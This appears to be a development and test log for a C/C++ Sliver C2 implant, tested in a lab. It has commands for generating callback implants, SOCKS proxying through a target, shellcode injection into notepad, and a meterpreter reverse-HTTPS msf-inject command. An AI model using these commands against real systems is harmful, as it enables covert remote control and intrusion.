### 55.10 复测（14:36）：非 `--debug` 仍掉线 + 诊断增强（2026-12-17，待复测）

- 复测结论（`544e594`）：`--debug` 生成不复现；非 `--debug`（Release，含 `--debug-file`）必现：
  `socks5 start -H 127.0.0.1 -P 1083` → `curl --socks5-hostname 127.0.0.1:1083 http://192.168.109.154:8000/` 返回后 `ping` 报
  `rpc error: code = Internal desc = implant connection closed`；植入体进程还在，CPU 占用高。
- 服务端日志：14:36:52 `CreateSocks`；14:36:54 之后该会话静默 ~15 s；14:36:57 Ping → 14:36:59 `implant connection closed`；
  14:37:09 起 ~1650 req/s 轮询风暴。
- 本轮改动（`97 #84`、`97 #100`）：`--debug-file` Release 的日志宏可见性修复（现在会写 socks/http 的 INFO/WARN 行）；
  `http_session` 静默失败分支加 `LOG_WARN`；`session` 循环 `recv()<0` 后 10 ms 退避（消除 CPU 空转，不改 60 s 重连逻辑）。
- 复测步骤：`generate-cpp --http https://192.168.109.1:8443 --os windows --arch amd64 --format exe --toolchain mingw --debug-file C:\Users\Dokey\Desktop\sock5.log --save ...`
  （**不加** `--debug`）→ 运行 → `socks5 start -H 127.0.0.1 -P 1083` → `curl --socks5-hostname 127.0.0.1:1083 http://192.168.109.154:8000/` → `ping`。
  期望：日志文件出现 `socks: tunnel … opened` / `closed by the peer` / `relay finished` 等行；若仍掉线，把 `sock5.log` 全部内容发回定位阻塞点。

### 55.11 根因定位与修复（14:59 复现，2026-12-17，待复测）

- 现场：`--debug-file` Release 植入体日志止于 `socks: … relay finished`；进程存活、CPU 高。
  服务端：会话 14:59:04；14:59:22–25 post 连接 6 个请求后静默 15 s；14:59:30 Ping `implant connection closed`；
  14:59:40 起 poll 连接 ~60 req/s 空转（10 ms 退避生效）。
- 根因：会话读循环在 `sliver_http_session_recv` 顶部 `session_flush` 里阻塞读 POST 响应；该批 POST 含 socks ACK 帧，
  服务端 `RelayImplantAcknowledgement` 要 `ToImplantMux`，而 `sendSocksDataToImplant` 正持锁等植入体 poll → 死锁；
  5 s 服务端 `connection.Close()`，15 s 植入体读超时后会话已不存在 → poll 空转。
- 修复（`97 #101`）：POST 归发送线程（`send` 无条件 flush，`recv` 不再 flush）；`http_session` 读失败加 WARN。
- 自测：MinGW/MSVC/WSL 构建 + ctest 15/16。
- 复测：重生成 https 植入体（`--debug-file`，不加 `--debug`）→ `socks5 start -H 127.0.0.1 -P 1083` →
  `curl --socks5-hostname 127.0.0.1:1083 http://192.168.109.154:8000/` → `ping` / `whoami` 重复 3–5 次；
  Windows+Linux；抽测 mtls session 与 40 MiB 吞吐。

#### 55.11.1 复测结果（2026-12-17 15:14，Windows `session+https`，**PASS**）

- 产物：`EXCITED_FILL.exe`（`@ a84dd439`，655872 B，sha256 `9d350964…`），`--debug-file C:/Users/Dokey/Desktop/sock5.log`（Release）。
- 会话 `c9428d7d`（`EXCITED_FILL`，windows/amd64，pid 6996）。
- `socks5 start -H 127.0.0.1 -P 1082`（`-P 1081` 被旧代理监听占用，属正常绑定冲突）→ `curl --socks5-hostname 127.0.0.1:1082 http://192.168.109.154:8000/` **返回目录结果** → `ping` 得 `Pong 229902`；**会话未掉线**。
- 植入体 `sock5.log`：
  `session: registered as EXCITED_FILL …` → `socks: tunnel 12516157758333454715 opened (auth=none, flow=V1)` →
  `relay to 192.168.109.154:8000 open` → `closed by the peer` → `relay finished`。
  这次日志里已能看到 `closed by the peer`（`a84dd43` 解决了会话读循环阻塞、服务端正常关断流程）。
- 说明：`97 #100/#101`、`104 §55.9–55.11` 的「非 debug 掉线 / 高 CPU / 日志不可见」三件事此轮全部收口：根因分别是旧 socket 竞争、HTTP 会话读循环在 POST 响应读上死锁、日志宏在 TU 间不可见。
- 待补测（回归）：Linux `session+https` 同流程、`session+mtls` 目录页回归、40 MiB 大文件吞吐（`a84dd43` 取消了 POST 合批，吞吐可能变化）。

#### 55.11.2 回归补测（2026-12-17 15:32，用户确认 **PASS**）

- Linux `session+https`：同流程（`socks5` → `curl` → `ping`）通过；
- `session+mtls`：目录页回归通过；
- 40 MiB 大文件：`socks5` 下载通过（无掉线）。具体吞吐数值未另行记录。
- 结论：`97 #99/#100/#101`、`97 #84` 全部收口；`a84dd43` 取消 POST 合批后功能正确。

---

## 56. `extensions load / install / rm` 与 `wasm`（call-extension / WASI 路径）（2026-12-17，待验收）

### 56.1 命令与 RPC 面

| 控制台命令 | 走哪里 | 说明 |
|---|---|---|
| `extensions load <dir>` | 客户端本地（客户端编排） | 临时加载本地扩展目录（读 `extension.json`，注册其中的命令），不发植入体 RPC；运行扩展命令时才发生 RPC |
| `extensions install <dir\|.tar.gz>` | 客户端本地 | 拷贝扩展到客户端扩展目录 `~/.sliver/extensions/<name>`，并注册命令 |
| `extensions rm <name>` | 客户端本地 | 删除客户端扩展目录/命令（会 Confirm 询问） |
| `extensions list` | `ListExtensionsReq`（92） | 列出植入体已注册的扩展（此前已 PASS） |
| 扩展命令（如 `hello`） | `ListExtensionsReq`（92）→ `RegisterExtensionReq`（90）→ `CallExtensionReq`（91） | 客户端把 `.wasm` 按 sha256 命名注册，再调用；请求/响应同号 90/91/92 |
| `wasm <file.wasm> [args...]` | `RegisterWasmExtensionReq`（120→122）→ `ExecWasmExtensionReq`（125→126） | 客户端把模块 gzip 后注册（Name=文件名），再执行；`--file/--dir` 作为 MemFS 随请求发送 |
| `wasm ls` | `ListWasmExtensionsReq`（123→124） | 列出内存缓存的 wasm 模块名 |

### 56.2 本轮 C 植入体实现

- **构建**：`generate-cpp` 的 cppbuild 配置加上 `-DSLIVER_ENABLE_WASM_EXT=ON`（与官方 Go 植入体一致，官方始终带 WASI 扩展运行时）。MinGW `.exe` 体积 763904 B（此前 gate-off 为 ~640 KiB），wasm3 为 vendor + 自写 WASI 垫片（`src/ext/ext_run.c`），Unix 链 `-lm`。
- **`wasm` RPC 族**（`src/rpc/handlers/ext.c` + `dispatch.c` + `proto.c`）：
  - `RegisterWasmExtensionReq{Name=1, WasmGz=2}`：gz 模块按名缓存在内存（上限 16 个 / 单模块 32 MiB / 总 64 MiB；同名覆盖）；
  - `DeregisterWasmExtensionReq{Name=1}`：删除或回 `Wasm extension not registered`；
  - `ListWasmExtensionsReq`：返回 `Names`（field 1 repeated）；
  - `ExecWasmExtensionReq{Name=1, Args=2[], Interactive=3, MemFS=4 map, TunnelID=8}`：解 gz → WASI `_start`，argv=`["wasi"]+args`，MemFS 作为 preopen `.`，回复 `ExecWasmExtension{Stdout=1, Stderr=2, ExitCode=3, Response=9}`；非零退出码时按参考实现把 `exit_code: N` 追加到 stderr；模块不存在时回 `Response.Err`（参考实现是静默丢包，会让 RPC 挂住）。
  - **`--pipe`（Interactive / TunnelID≠0）不支持**：显式回 `interactive (--pipe) mode is not supported by this implant`。
- **`CallExtension` 的 WASI 路径**：`CallExtensionReq.Args` 原来只做大小限制、被忽略；现在按空白切分为 argv，并统一 `argv[0]="wasi"`（`docs/refactor/51-wasm-abi.md` 的 Args→argv 约定）。
- **运行时 API**（`include/sliver/ext.h`、`src/ext/ext_run.c`）：新增 `sliver_ext_run_mem()`（内存模块 + stdout/stderr 分离 + exit code）；旧的 `sliver_ext_run()` 保持「stdout+stderr 合并」语义不变（CallExtension 与 test_ext 仍用）。
- **自测**：WSL gate-ON ctest **18 项 / 17 通过**（旧 `config_self_check` 失败不计），新增 `ext_runner` 与 `wasm_rpc`（真实 handler 级：gzip 注册 → list → exec hello → 缺失报错 → deregister → 二次 deregister 报错）；MinGW / MSVC gate-ON 构建通过，gate-OFF 构建仍通过（WSL 16 项、MinGW、MSVC）。
- 记录：`97 #102`；补丁：`implant-cpp/build/patch/wasm_ext_runtime.py`、`wasm_ext_rpc.py`、`wasm_callargs.py` 等。

### 56.3 验收步骤（Windows 目标，详细版）

> 下面所有「本机」= 操作者 Windows 机器（跑 console / sliver-server 的那台，`D:\GOPATH\src\C2\sliver`）。
> **wasm 夹具、data.txt、ext-hello 目录都在操作者本机创建**；目标 VM 上只需要放并运行生成的 implant exe，别的什么都不用拷。

**0. 前置检查（一次性）**

1. server 已经是重编后的新二进制（见 `§56.5`）：重启过、用的是 `sliver-server-wasm.exe`（或替换过的经 `562d8a6b` 重编的 `sliver-server.exe`）。
2. listener 已存在：`listeners` 能看到 mtls `192.168.109.1:8888`（或 https `192.168.109.1:8443`）。
3. 本机夹具存在（仓库自带，无需新建）：
   - `D:\GOPATH\src\C2\sliver\implant-cpp\tests\fixtures\wasi-hello.wasm`（stdout 打印 `hello\n`，exit 0）
   - `D:\GOPATH\src\C2\sliver\implant-cpp\tests\fixtures\wasi-cat.wasm`（先写 preopen 名，再按固定名 **`data.txt`** 打开并打印其内容）

**1. 生成 Windows implant（本机 console）**

```text
generate-cpp --mtls 192.168.109.1 --os windows --arch amd64 --format exe --toolchain mingw --save D:/GOPATH/src/C2/sliver/output/
```

- 期望 `artifact` 约 **746 KiB（763904 B 左右）**，并给出 `Implant saved to …\output\<名字>.exe`。
- 若还是约 597 KiB（611328 B），说明 server 仍是旧构建 → 回到 `§56.5`。

**2. 在目标 VM 上运行（VM 侧只需这一步）**

- 把上一步 `output\<名字>.exe` 拷进 Windows VM（192.168.109.154，桌面即可）。
- VM 上先清掉旧植入体进程（任务管理器结束之前那批 implant exe，或 `taskkill /IM <旧名字>.exe /F`），再双击/命令行运行新 exe。
- 本机 console：`sessions` 看到新会话 → `use <会话ID>`；确认会话名 = 刚生成的 `<名字>`（不是上一轮遗留的旧植入体）。

**3. `wasm ls`（应空）**

```text
wasm ls
```

期望：`No wasm extensions registered`。

**4. `wasm` 注册 + 执行 hello（本机文件）**

```text
wasm D:/GOPATH/src/C2/sliver/implant-cpp/tests/fixtures/wasi-hello.wasm
```

期望输出：

```text
[*] Added 0 files from 0 directories to memfs (0 B)
[*] Registering wasm extension 'D:/GOPATH/src/C2/sliver/implant-cpp/tests/fixtures/wasi-hello.wasm' ...
[*] Executed wasm extension 'wasi-hello.wasm' successfully
hello
```

（`hello` 为模块 stdout 原样输出；注册名 = `filepath.Base` = `wasi-hello.wasm`。）
随后：

```text
wasm ls
```

期望列出 `wasi-hello.wasm`。

**5. MemFS（本机新建 `data.txt`）**

- 在本机新建文本文件 **`C:\Users\Dokey\Desktop\data.txt`**，内容一行 `memfs-ok`（带换行，共 9 字节）。
  **文件名必须是 `data.txt`**：`wasi-cat.wasm` 固定 `path_open("data.txt")`，而 MemFS 的键就是 `--file` 本地路径的 basename。
- 执行：

```text
wasm -f C:\Users\Dokey\Desktop\data.txt D:/GOPATH/src/C2/sliver/implant-cpp/tests/fixtures/wasi-cat.wasm
```

期望输出（关键看 `memfs-ok`）：

```text
[*] Adding 'C:\Users\Dokey\Desktop\data.txt' to memfs (9 bytes)
[*] Added 1 file(s) to memfs
…
[*] Executed wasm extension 'wasi-cat.wasm' successfully
memfs-ok
```

- `wasm ls` 现在应列出 `wasi-hello.wasm` 和 `wasi-cat.wasm`。

**6. `extensions install` → 扩展命令链路（本机新建 `ext-hello` 目录）**

1. 在本机建目录 `D:\GOPATH\src\C2\sliver\output\ext-hello\`
2. 把 `implant-cpp\tests\fixtures\wasi-hello.wasm` 拷为该目录下的 `hello.wasm`
3. 在该目录新建 `extension.json`，内容：

```json
{
  "name": "hello-ext",
  "version": "1.0.0",
  "extension_author": "test",
  "original_author": "test",
  "repo_url": "https://example.invalid",
  "commands": [
    {
      "command_name": "hello",
      "help": "test wasm extension",
      "files": [
        {"os": "windows", "arch": "amd64", "path": "hello.wasm"},
        {"os": "linux", "arch": "amd64", "path": "hello.wasm"}
      ],
      "arguments": []
    }
  ]
}
```

4. console 执行（提示确认时输入 `y`）：

```text
extensions install D:/GOPATH/src/C2/sliver/output/ext-hello
```

期望：安装成功提示，并新增命令 `hello`（`help` 里可见）。
5. 运行：

```text
hello
```

期望：

```text
[*] Executing hello ...
[*] Successfully executed hello
[*] Got output:
hello
```

（链路：`ListExtensions(92)` 判缓存 → `RegisterExtension(90)` 发 wasm（sha256 名）→ `CallExtension(91)` 执行，Args→argv。）

**7. `extensions load`（临时加载）**

- 先 `extensions rm hello-ext` 并确认，或者干脆重开 console（`load` 会提示命令已存在，确认覆盖 `y` 即可）。然后：

```text
extensions load D:/GOPATH/src/C2/sliver/output/ext-hello
```

期望：`Added hello command: test wasm extension`；再执行 `hello` 同样得到 `Got output: hello`。

**8. `extensions rm`（移除）**

```text
extensions rm hello-ext
```

确认 `y`，期望 `Extensions from hello-ext removed`；之后输入 `hello` 应提示命令不存在（补全里也消失）。

**9. 收尾**

```text
ping
whoami
wasm ls
```

期望：`Pong`、`whoami` 正常、`wasm ls` 仍列出已注册模块（内存缓存，直到植入体重连/退出）；会话不掉线。

### 56.3.1 Linux 目标（Kali 192.168.109.142）：同样的测试方式，仅 3 处不同

1. **生成**：仍在操作者本机 console 执行，把 `--os windows --toolchain mingw` 换成 `--os linux --arch amd64`（toolchain 用 zig，自动/或 `--toolchain zig`）：

   ```text
   generate-cpp --mtls 192.168.109.1 --os linux --arch amd64 --format exe --save D:/GOPATH/src/C2/sliver/output/
   ```

   产物在 `output/` 下，是 ELF 可执行文件（无 `.exe` 后缀）。
2. **运行**：把产物拷到 Kali（192.168.109.142），先清掉旧的 Linux implant 进程，`chmod +x <产物>` 后运行；本机 console `sessions` → `use <新会话>`（会话名应是新植入体名）。
3. **其余验收命令完全一样**：`wasm ls`、`wasm D:/GOPATH/src/C2/sliver/implant-cpp/tests/fixtures/wasi-hello.wasm`、`wasm -f …data.txt …wasi-cat.wasm`、`extensions install/load/rm` + `hello`。
   - 夹具 wasm、`data.txt`、`ext-hello/` 仍然在**操作者本机**（客户端读本地文件再发给植入体；WASI 模块本身跨平台）；Kali 上不需要创建任何测试文件。
   - `extension.json` 已带 `os: "linux", arch: "amd64"` 的 files 条目，客户端会按目标平台自动挑 `hello.wasm`（同一个 wasm 文件两个平台通用）。
   - Linux 上的期望输出与 Windows 相同。

### 56.4 判据与已知限制

- 判据：上述输出与预期一致、控制台无 RPC error、会话保持；`wasm ls` 列表与注册一致。
- 已知限制：`wasm --pipe` 交互模式未实现（明确报错，不静默）；`CallExtensionReq.Export/IsBOF/WantBOFOutputs` 仍不支持（WASI 模型无导出函数概念，维持原拒绝语义）；MemFS 目前按平铺文件名匹配（不做目录树）；`wasm` 的 `-X`（loot）等客户端本地行为不改。

### 56.5 复测记录（2026-12-17 15:51）：`exec-wasm: this build has no extension runtime (SLIVER_ENABLE_WASM_EXT=OFF)`

- 现场：用 `2569ccd8` 的 implant-cpp 生成 `EXCITED_BAKEWARE.exe`（611328 B，597 KiB）→ `wasm ls` 正常（`No wasm extensions registered`）→
  `wasm …/wasi-hello.wasm` 报 `rpc error: code = FailedPrecondition desc = exec-wasm: this build has no extension runtime (SLIVER_ENABLE_WASM_EXT=OFF)`。
- 原因：**运行中的 `sliver-server.exe` 是改动前（12-16）构建的旧二进制**，不带主仓库 `562d8a6b` 里 `server/cppbuild/cppbuild.go` 的
  `-DSLIVER_ENABLE_WASM_EXT=ON`。所以生成时 gate 仍是 OFF：C 植入体里 `wasm` 四个 handler 已编入（所以 `wasm ls` 能回空列表），但 `exec-wasm` 走
  `#else` 分支回了那句错误；产物 597 KiB 也就是 gate-OFF 的大小（gate-ON 实测 763904 B ≈ 746 KiB）。
- 处理：用当前源码重新编译 server 并重启：
  ```text
  cd D:/GOPATH/src/C2/sliver
  set CGO_ENABLED=0
  go build -mod=vendor -trimpath -tags "go_sqlite,server" -o sliver-server-wasm.exe ./server
  ```
  （本机已编好 `D:/GOPATH/src/C2/sliver/sliver-server-wasm.exe`，15:56，391659520 B）
  退出 console → 停止旧 `sliver-server.exe`（其终端 Ctrl+C 或 `taskkill /IM sliver-server.exe /F`）→ 用新二进制启动 server
  （替换旧 exe 或直接运行 `sliver-server-wasm.exe`，`~/.sliver` 数据不变）→ 重开 console。
- 验证：重新 `generate-cpp … --toolchain mingw --save output/`，`artifact` 应显示 **~746 KiB（763904 B 左右）**，而不是 597 KiB；
  再跑 `wasm …/wasi-hello.wasm` 应输出 `hello`。
- 备选（不推荐）：把 `cmake/SliverOptions.cmake` 里 `SLIVER_ENABLE_WASM_EXT` 默认改 ON 可以让旧 server 也带上运行时，但那样默认构建 763904 B 会超过
  `tests/scripts/size-budget.json` 的 default 760000 门限（gate-ON 属于 `-EnableWasm` 的 heavy 950000 预算），因此默认保持 OFF、由 cppbuild 显式打开。

### 56.6 复测记录（2026-12-17 16:22）：`wasm` 全 PASS；`extensions install` 打印帮助 → session 菜单缺子命令（已修）

**已通过（Windows Release，session+mtls，`FASHIONABLE_CAMEO @ 2569ccd8`，746 KiB / 763904 B）**

| 步骤 | 实际输出 | 判定 |
|---|---|---|
| `wasm ls` | `No wasm extensions registered` | PASS |
| `wasm …wasi-hello.wasm` | `Executed wasm extension 'wasi-hello.wasm' successfully` + `hello` | PASS |
| `wasm ls` | `wasi-hello.wasm (cached)` | PASS |
| `ping` | `Pong 45546` | PASS |
| `wasm -f C:\Users\Dokey\Desktop\data.txt …wasi-cat.wasm` | `Added 0 file(s) to memfs`（无输出）| 预期：`-f` 读的是**操作者本机**文件；`C:\Users\Dokey\…` 是 VM 路径，本机没有 → 0 个文件（已在 §56.3 写明用本机文件） |
| `wasm -f D:/GOPATH/src/C2/sliver/output/data.txt …wasi-cat.wasm` | `Added 1 file(s) to memfs` + `Executed … successfully` + `memfs-ok` | PASS（MemFS）|
| `wasm ls` | `wasi-hello.wasm (cached)`、`wasi-cat.wasm (cached)` | PASS |

**缺陷：`extensions install <dir>` 在会话里输出的是 `extensions` 帮助（只列出 `list`）**

- 原因（客户端侧，非植入体）：服务端 console 同时有两套命令树；会话/植入体菜单用的是 `extensions.SliverCommands`（`client/command/extensions/commands.go`），它只注册了 `list`
  （`extensions` 在 client 菜单 `/server.go` 里才有 `load/install/rm`）。会话里 `extensions install` 不是子命令 → cobra 打印帮助。
- 修复（client/command/extensions）：
  - `commands.go`：抽出 `extensionLoadCmd / extensionInstallCmd / extensionRemoveCmd`，**会话菜单 `SliverCommands` 与 client 菜单 `Commands` 共用**（三者都是本地文件操作，不需要会话）；
  - `install.go`：安装成功后读取装好的 manifest（`~/.sliver/extensions/<name>/extension.json`）并**立即把扩展命令注册进当前菜单**（以前只有启动 console 时才在 `client/command/sliver.go` 里注册），并提示 `Added <cmd> command: <help>`；
  - `remove.go` + `load.go`：登记 `命令名→{cobra 命令, 所属 root}`；`extensions rm <name>` 删除后把 cobra 命令从菜单移除（以前命令会留到重启，报 `No extension command found`）。
- 服务端 console（`sliver-server`）内嵌了 client 命令树，所以要**重启 server** 才能生效；本机已重编 `D:/GOPATH/src/C2/sliver/sliver-server-wasm2.exe`（16:24，391666688 B，含本次 client 修复 + `562d8a6b`）。
- 复测：退出 console/停旧 server → 运行 `sliver-server-wasm2.exe`（VM 上的植入体会自动重连；没有就重跑 `FASHIONABLE_CAMEO.exe`）→ `use` 会话：
  - `extensions` 帮助里应出现 `install`、`load`、`rm`、`list`；
  - `extensions install D:/GOPATH/src/C2/sliver/output/ext-hello`（y）→ `Installing …` → `Added hello command: test wasm extension`；
  - `hello` → `Successfully executed hello` + `Got output: hello`；
  - `extensions rm hello-ext`（y）→ `Extensions from hello-ext removed`，`hello` 命令即时消失；
  - `extensions load D:/GOPATH/src/C2/sliver/output/ext-hello` → 加回 `hello`，再运行成功。

#### 56.6.1 复测（16:45，server console）：install/load/rm 可见；确认提示与执行输出说明

- 新 server（`sliver-server-wasm2.exe`）的会话菜单 `extensions` 已列出 `install / list / load / rm`（PASS）。
- `extensions install D:/GOPATH/src/C2/sliver/output/ext-hello` 输出：
  `Installing extension 'hello-ext' (1.0.0) ...` → `Added hello command: test wasm extension`（PASS）。
- **没有出现确认 `y` 是正常的**：只有目标扩展已存在时才提示 `Overwrite current install?`；首次安装不询问。`extensions rm` 每次都会 Confirm。
- `Successfully executed hello` / `Got output: hello` 是**运行扩展命令 `hello` 的输出**，不是 install 的输出：install 打印 `Added hello command` 后，需在同一会话里再输入 `hello` 才会出现。
- 客户端（独立 `sliver-client`，GoLand 运行配置 package `github.com/bishopfox/sliver/client`，tags `go_sqlite,client`）也从同一份 `2df7517c` 源码编出：
  `D:/GOPATH/src/C2/sliver/sliver-client-wasm.exe`（16:46，86180864 B）；用 GoLand 配置运行会自动重编，或直接跑这个 exe。
- 复测顺序（任一 console）：`extensions install …ext-hello` → 看到 `Added hello command: …` → 输入 `hello` → 期望 `Executing hello ...` / `Successfully executed hello` / `Got output: hello` → `extensions rm hello-ext`（确认 y）→ `hello` 消失 → `extensions load …ext-hello` → `hello` 重新出现且可执行。

#### 56.6.2 最终验收记录（Windows 2026-12-17 / Linux 2026-12-19，**PASS**）

**Windows（server console，session `NEGATIVE_TRASH`，session+mtls，植入体 `2569ccd8`）**

| 步骤 | 输出 | 判定 |
|---|---|---|
| `extensions` | 列出 `install / list / load / rm` | PASS |
| `extensions install D:/GOPATH/src/C2/sliver/output/ext-hello` | `Installing extension 'hello-ext' (1.0.0) ...` → `Added hello command: test wasm extension`（首次安装无确认提示） | PASS |
| `hello` | `Successfully executed hello` + `Got output: hello` | PASS |
| `extensions rm hello-ext` | `Extensions from hello-ext removed` | PASS |
| `extensions load …ext-hello` → `hello` | `Added hello command: …` → `Successfully executed hello` + `Got output: hello` | PASS |
| `extensions rm hello-ext` → `extensions list` | `Loaded extensions:` 一行 sha256 `268ff2b9…`（植入体侧注册表；客户端 `rm` 只删本地安装与命令，符合预期） | PASS |

**Linux（session `COMPETITIVE_HARDWARE`，`generate-cpp --os linux --arch amd64` → zig 自动，842 KiB / 861480 B，`2569ccd8`，Kali 192.168.109.142）**

| 步骤 | 输出 | 判定 |
|---|---|---|
| `wasm …/wasi-hello.wasm` | `Executed wasm extension 'wasi-hello.wasm' successfully` + `hello` | PASS |
| `wasm ls` | `wasi-hello.wasm (cached)` | PASS |
| `wasm -f /home/kali/Desktop/sl.c …wasi-cat.wasm` | `Added 0 file(s) to memfs`（该路径在 Kali 上，不在操作者本机 → 0 个文件，预期） | 预期行为 |
| `wasm -f D:/GOPATH/src/C2/sliver/output/data.txt …wasi-cat.wasm` | `Adding 'D:/GOPATH/src/C2/sliver/output/data.txt' to memfs (0 bytes)` + `Added 1 file(s)` + `Executed … successfully`，**无 `memfs-ok`** | 见下方说明 |
| `extensions install/load/rm` + `hello`（两次 install→hello→rm、load→hello→rm） | `Added hello command: …` / `Successfully executed hello` / `Got output: hello` / `Extensions from hello-ext removed` | PASS |
| `extensions list` | 一行 sha256 `268ff2b9…`（同上，植入体侧注册表） | PASS |
| `ping` / `whoami` / `ls` | `Pong 900649` / `Logon ID: kali` / 目录列表正常 | PASS |

> **Linux memfs 没有打印 `memfs-ok` 的原因**：操作者本机的 `D:/GOPATH/src/C2/sliver/output/data.txt` 在 11:25:14 被重建成了 **0 字节**（控制台日志：`Adding '…data.txt' to memfs (0 bytes)`）。模块读到的是空文件，所以没有输出 —— 不是缺陷。把本机 `data.txt` 写回 `memfs-ok`（9 字节，带换行）后重跑 `wasm -f D:/GOPATH/src/C2/sliver/output/data.txt D:/GOPATH/src/C2/sliver/implant-cpp/tests/fixtures/wasi-cat.wasm` 应输出 `memfs-ok`（Windows 12-17 那次 9 字节数据已验证过）。
> **`-f` 永远读操作者本机文件**：`C:\Users\Dokey\…`、`/home/kali/…` 这类目标机路径不会被打进 MemFS（`Added 0 file(s)`），这是预期行为。

#### 56.6.3 补测（2026-12-19）：`data.txt` 写回内容后 `wasm -f` 输出 `memfs-ok`（PASS）

- Linux 会话 `COMPETITIVE_HARDWARE`：`wasm -f D:/GOPATH/src/C2/sliver/output/data.txt D:/…/wasi-cat.wasm` →
  `Added 1 file(s) to memfs` → `Executed wasm extension 'wasi-cat.wasm' successfully` → `memfs-ok`。
- 结论：`extensions load/install/rm` + `wasm` 双平台**全部验收 PASS**（Windows 12-17、Linux 12-19）。

---

## 57. execute-shellcode / msf / msf-inject（2026-12-19；Windows/Linux 大部分 PASS，剩 3 条待补）

### 57.1 状态速览

| 项 | Windows | Linux |
|---|---|---|
| `execute-shellcode <file>`（Pid=0，本地执行） | **PASS**（INTEGRAL_STRAP @8da913e4） | **PASS**（CHILLY_READ @8da913e4，`/tmp/sliver_task_ok`=`ok`） |
| `execute-shellcode -r <file>`（RWX 页） | **PASS** | 未单测（`rwx_pages` 在 POSIX 被忽略、统一 `mprotect` RX，与 Go 一致） |
| `execute-shellcode --pid <pid> <file>` | **PASS**（注入 notepad PID 4292，输出 `Executed shellcode on target`） | **PASS**（`--pid 1` 返回 `Executed shellcode on target`，no-op 对齐 Go） |
| `msf --payload … --lhost … --lport …`（Pid=0） | **PASS**（Task 成功；控制台显示 `Failed to inject payload:` 空错误，见 57.3） | **PASS**（同左） |
| `msf-inject --pid <pid> …` | **PASS**（`--pid 5048`，两次执行；第二次 VM 弹出新 notepad 窗口 = 可见注入成功） | **PASS**（`--pid 1` no-op 成功） |

已通过的原始输出（2026-12-19）：

- Windows `INTEGRAL_STRAP`（@8da913e4）：`execute-shellcode …shellcode-ret.bin` → `[*] Executed shellcode on target`；`execute-shellcode -r …shellcode-ret.bin` → 同；
  `execute-shellcode --pid 4292 …w64_notepad.bin` → 同（`ps -f` 显示 notepad.exe=4292）。
- Linux `CHILLY_READ`（@8da913e4）：`execute-shellcode …shellcode-linux-x64-writefile.bin` → `[*] Executed shellcode on target`；
  `ls /tmp` 出现 `sliver_task_ok`（3 B），`cat /tmp/sliver_task_ok` → `ok`。
- 两平台：`msf --payload meterpreter_reverse_https --lhost 192.168.109.1 --lport 4444` → `[!] Failed to inject payload:`（空）= 成功（见 57.3）。

### 57.2 还需要补的 3 条（逐条照抄；都在 console 的会话提示符下输入）

规则：**测试文件都在操作者本机**（console 这台 Windows），不用拷到目标 VM；`<PID>` 换成 `ps` 里查到的进程号。

**S1 · Windows：`msf-inject`（必须带 `--lhost`/`--lport`/`--payload`）**

```text
ps -f
```

找 `notepad.exe` 的 Pid（示例里是 4292），然后：

```text
msf-inject --pid 4292 --payload meterpreter_reverse_https --lhost 192.168.109.1 --lport 4444
```

期望控制台：`[!] Failed to inject payload:`（后面没有错误文本）= Task 成功（上游打印反转，见 57.3）。
*上次你输入的是 `msf-inject --pid 4292`，缺 `--lhost` → client 在发请求前报 `Invalid lhost '', see help msf-inject`，不是植入体问题。*

可选可见效果（本机 PowerShell，把 msfvenom 替身的输出换成弹 notepad 的 shellcode）：

```powershell
Copy-Item D:\GOPATH\src\C2\sliver\output\w64_notepad.bin D:\GOPATH\src\C2\sliver\output\msfshim\payload.bin -Force
```

然后再跑 `msf-inject …`（或 `msf --lhost … --lport …`）：VM 上应弹出 notepad 窗口（注入成功）；测完可把 `payload.bin` 还原为 1 字节 `C3`。

**S2 · Linux：`execute-shellcode --pid`（Go 在 Linux 是 no-op）**

```text
execute-shellcode --pid 1 D:/GOPATH/src/C2/sliver/implant-cpp/tests/fixtures/shellcode-ret.bin
```

期望：`[*] Executed shellcode on target`；`/tmp/sliver_task_ok` 不会变化（官方 Go 的 Linux `RemoteTask` 直接返回成功、不注入）。

**S3 · Linux：`msf-inject`（no-op）**

```text
msf-inject --pid 1 --payload meterpreter_reverse_https --lhost 192.168.109.1 --lport 4444
```

期望：`[!] Failed to inject payload:`（空 = 成功；Linux 不注入是官方行为）。

### 57.3 判读规则（避免误判）

- `execute-shellcode`：`[*] Executed shellcode on target` = 成功；`task: …` / `rpc error …` = 失败。
- **`msf` / `msf-inject` 的打印是反的**（上游 client 代码 `client/command/exec/msf.go` 的 `PrintMsfRemote`）：
  成功（`Task.Response.Err == ""`）→ 打印 `[!] Failed to inject payload: `（空错误）；
  失败（Err 非空）→ 打印 `Executed payload on target`。**判定成功看「错误为空 / 目标侧效果」，不要把 `Failed to inject payload:` 当成失败。**
- `Invalid lhost ''` / `Invalid pid '-1'` = client 参数校验，未发 RPC（补 `--lhost` / `--pid` 重试即可）。
- `msf` 需要 server 主机 PATH 有 `msfvenom`；本机没有时用替身 `D:\GOPATH\src\C2\sliver\output\msfshim\msfvenom.exe`（把同目录 `payload.bin` 原样写 stdout）。
  如果 `msf` 报 `msfvenom not found in PATH`，在**启动 server 的终端**里先加 PATH 再启动：

```powershell
$env:PATH = "D:\GOPATH\src\C2\sliver\output\msfshim;" + $env:PATH
.\sliver-server-wasm2.exe
```

  当前这轮 `msf` 已返回 Task 成功，说明 server 已能调到 msfvenom（替身或真实），无需重开。

### 57.4 夹具（都在本机，直接抄路径）

- `D:/GOPATH/src/C2/sliver/implant-cpp/tests/fixtures/shellcode-ret.bin`（1 B，`C3`，最小成功用例，两平台通用）
- `D:/GOPATH/src/C2/sliver/implant-cpp/tests/fixtures/shellcode-linux-x64-writefile.bin`（94 B，写 `/tmp/sliver_task_ok` 后退出）
- `D:/GOPATH/src/C2/sliver/output/w64_notepad.bin`（279 B，Kali msfvenom 生成：`windows/x64/exec CMD=notepad.exe`）
- 不在本轮必测：`execute-shellcode --interactive`（依赖 shell/PTY + tunnel）、`-S`（shikata-ga-nai 由 server 编码）、PE 输入（Donut 由 server 转 shellcode）——都属 server 侧能力，与植入体 TaskReq 无关。

### 57.5 改动摘要（子模块 `8da913e`）

- `TaskReq.Pid == 0` → `sliver_local_shellcode()`：Windows `VirtualAlloc`(RW/RWX)→拷贝→非 rwx 改 RX→`CreateThread`；POSIX `mmap`→`mprotect` RX→`fork` 子进程（关 fd≥3）→调用→`_exit(0)`，父 `waitpid`，信号/非零退出=失败。
- `Pid != 0`：Windows 远程注入（原有 OpenProcess/VirtualAllocEx/WriteProcessMemory/(VirtualProtectEx)/CreateRemoteThread）；POSIX `sliver_inject_shellcode` 改为返回 0 no-op（对齐 Go Linux/Darwin `RemoteTask return nil`）。
